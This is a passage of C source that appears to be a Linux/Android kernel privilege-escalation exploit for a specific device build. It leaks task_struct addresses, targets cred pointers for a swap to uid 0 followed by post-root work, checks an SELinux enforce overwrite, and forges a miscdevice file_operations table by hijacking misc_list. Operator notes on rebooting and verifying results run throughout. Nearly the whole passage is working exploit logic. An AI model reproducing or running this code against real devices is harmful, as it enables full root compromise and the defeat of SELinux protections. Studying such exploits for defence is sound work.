            pthread_t act;
            int pr = pthread_create(&act, NULL, act_thread, NULL);
            lg("[act] pthread_create rc=%d (the next leak must name this "
               "thread)\n", pr);
            lg_sync();
            usleep(120000);
        }
        /* read the gadget back from inside this process: main may syscall even
         * though the victim's window is burned. */
        if (gadget_read16(&glo, &ghi) == 0) {
            lg("[gadget] payload=%#llx  collateral(side-write value)=%#llx\n",
               (unsigned long long)glo, (unsigned long long)ghi);
            if (g_spawn_target) {
                uint64_t node = glo;
                uint64_t task = node - 0x508ULL;      /* task->tasks */
                lg("[target] tasks.tail node=%#llx -> task_struct=%#llx\n",
                   (unsigned long long)node, (unsigned long long)task);
                lg("[target] this process is the list tail (newest task), so if "
                   "that is us: real_cred=%#llx cred=%#llx\n",
                   (unsigned long long)(task + Y7S_TASK_REAL_CRED),
                   (unsigned long long)(task + Y7S_TASK_CRED));
                lg("[target] VERIFY comm: --wptr %#llx 0x%llx --rawx  (want "
                   "%s in the payload)\n",
                   (unsigned long long)(node + 0x2D0ULL),
                   (unsigned long long)Y7S_BOOTID_DATA, g_target_comm);
                if (g_uid0_mode) {
                    /* The next runs aim a cred *pointer* swap at our own
                     * task+0x640 (cred; real_cred lives at 0x800 in this
                     * build - prepare_creds/copy_creds both say so).  Only
                     * this task_struct changes, so this task does the work:
                     * poll until geteuid() flips, then act.  Nothing here
                     * needs a path lookup, and the side write of the swap
                     * lands in the donor cred, not in our task. */
                    lg("[target] swap plan: --wptr <donor cred> %#llx --rawx --rawl\n",
                       (unsigned long long)(node - 0x508ULL + Y7S_TASK_CRED));
                    lg_sync();
                    for (i = 0; i < g_fork_after * 5; i++) {
                        if (getuid() == 0) break;
                        usleep(200000);
                    }
                    lg("[target] after %d ticks: uid=%d euid=%d (0/0 means the "
                       "swap landed)\n", i, (int)getuid(), (int)geteuid());
                    lg_sync();
                    if (getuid() == 0)
                        post_root_work();
                    for (;;) {
                        sleep(20);
                        lg("[target] alive uid=%d euid=%d\n",
                           (int)getuid(), (int)geteuid());
                        lg_sync();
                    }
                }
                lg("[target] waiting up to 60 s for %s, then forking anyway "
                   "(the sid=1 cred cannot reach the filesystem: the kernel "
                   "type has no file access in this policy)\n", G3_GO_FILE);
                lg_sync();
                for (i = 0; i < g_fork_after * 5; i++) {
                    int t;
                    if (access(G3_GO_FILE, F_OK) == 0) break;
                    /* the shell domain may open /proc/self/status, the kernel
                     * domain may not: the first failure is the proof that both
                     * cred writes landed, so it is also the synchroniser. */
                    t = open("/proc/self/status", O_RDONLY);
                    if (t < 0) break;
                    close(t);
                    usleep(200000);
                }
                lg("[target] pre-probe: /proc/self/status %s after %d ticks\n",
                   open("/proc/self/status", O_RDONLY) < 0 ? "DENIED (rooted)"
                                                          : "readable (still shell)",
                   i);
                lg_sync();
                /* main itself is the root task now: run the capability matrix
                 * here and publish the verdict in our own comm (readable from
                 * /proc even if every file syscall is denied). */
                {
                    char pline[300];
                    int flags = probe_matrix(pline, (int)sizeof(pline));
                    probe_encode_comm(flags);
                    lg("[target] probe flags=%#x %s\n", flags, pline);
                    lg_sync();
                }
                lg("[target] go -> main forks; the child gets a laundered cred "
                   "(prepare_creds), proof file %s\n", G3_PROOF_FILE);
                lg_sync();
                {
                    pid_t pid = fork();
                    if (pid == 0) {
                        carrier_child();
                        _exit(0);
                    }
                    lg("[target] forked pid=%d\n", (int)pid);
                    lg_sync();
                }
                for (;;) {
                    sleep(20);
                    lg("[target] alive\n");
                    lg_sync();
                }
            }
        } else {
            lg("[gadget] read failed errno=%d (boot_id .data not pointing at a "
               "mapped address?)\n", errno);
        }
        if (g_keeper) {
            lg("[keeper] resident; victim tid=%d window stays; never kill me\n",
               atomic_load(&g_victim_tid));
            lg_sync();
            for (;;) {
                pause();
                lg("[keeper] heartbeat\n");
                lg_sync();
            }
        }
        lg_sync();
        _exit(0);
    }

    /* [5b] G4 write8 mode: verify the payload and leave */
    if (g_w8_mode) {
        char b[64];
        int n = -1;
        usleep(200000);
        fd = open("/sys/fs/selinux/enforce", O_RDONLY);
        if (fd >= 0) {
            n = (int)read(fd, b, sizeof(b) - 1);
            close(fd);
        }
        if (n > 0) {
            b[n] = 0;
            lg("[w8] verify /sys/fs/selinux/enforce = %s", b);
        } else {
            lg("[w8] verify read failed errno=%d\n", errno);
        }
        lg("[w8] stamp rc=%d errno=%d, DONE (write8 is non-destructive: "
           "misc_list untouched)\n",
           atomic_load(&g_stamp_rc), atomic_load(&g_stamp_errno));
        lg_sync();
        _exit(0);
    }

    /* [5] observe --------------------------------------------------------- */
    memset(&forged, 0, sizeof(forged));
    fd = open(G3_DEV_NODE, O_RDWR | O_CLOEXEC);
    if (fd < 0) {
        lg("[open] %s errno=%d (unexpected: the walk should still succeed, "
           "the real entry is only bypassed)\n", G3_DEV_NODE, errno);
        lg("[verdict] MISS (open failed)\n");
        lg_sync();
        for (;;) { sleep(1); }
    }
    lg("[open] fd=%d (f_op is the forged table if the walk was hijacked)\n", fd);
    g3_probe_fd(fd, &forged);
    g3_probe_print("forged", &forged);

    /* close is safe by construction: flush/release/fasync slots are 0 */
    close(fd);

    {
        /* The discriminator is the ioctl errno and nothing else.
         * In this geometry fops.mmap lands on waiter.tree.rb_right (0x98), so
         * mmap() must NEVER be issued on the forged fd: do_mmap would follow
         * f_op->mmap and BLR into the window.  vfs_ioctl with
         * f_op->unlocked_ioctl == 0 returns -ENOTTY before any driver code,
         * while the real ion device answers -EINVAL for the same command
         * (both frozen in the dumps directory, run.out of g3_run2). */
        int hit_ioctl = (forged.ioctl_err == ENOTTY &&
                         baseline.ioctl_err != ENOTTY);
        int hit = hit_ioctl;
        lg("[verdict] %s  (ioctl:%d%s  read:%d lseek:%d)\n", hit ? "HIT" : "MISS",
           forged.ioctl_err,
           hit_ioctl ? " =-ENOTTY vs real ion -EINVAL: decisive" : "",
           forged.read_err, forged.lseek_err);
        if (hit) {
            lg("[verdict] the forged miscdevice is live: misc_list.head.next = "
               "%#llx (R), list.next = %#llx (A-8)\n",
               (unsigned long long)g_geo.R, (unsigned long long)g_geo.pc);
            lg("[verdict] TERMINAL STATE. Reboot the device NOW "
               "(scripts/y7adb.sh reboot). Do not run another kernel "
               "experiment on this boot.\n");
        } else {
            lg("[verdict] no forged fops observed: either the erase did not "
               "happen or the geometry is off. Do NOT retry on this boot; "
               "pull pstore and diff against notes/G3-DESIGN-Y7S.md §7.\n");
        }
        lg_sync();
    }

    /* park: keeps the victim's window (and therefore the forged table) alive
     * while the operator reboots.  The victim itself never enters the kernel.
     * Do NOT kill this process while the forged miscdevice may still be
     * reachable: freeing the parked stack turns misc_list.head.next into a
     * dangling stack pointer.  Reboot instead. */
    lg("[park] parked; heartbeat every %d ms. Reboot the device; do not kill "
       "this process while a forge may be live.\n", wait_ms);
    for (;;) {
        sleep((unsigned)(wait_ms / 1000 > 0 ? wait_ms / 1000 : 1));
        lg("[park] alive; reboot when the verdict is recorded\n");
        lg_sync();
    }
    return 0;
}
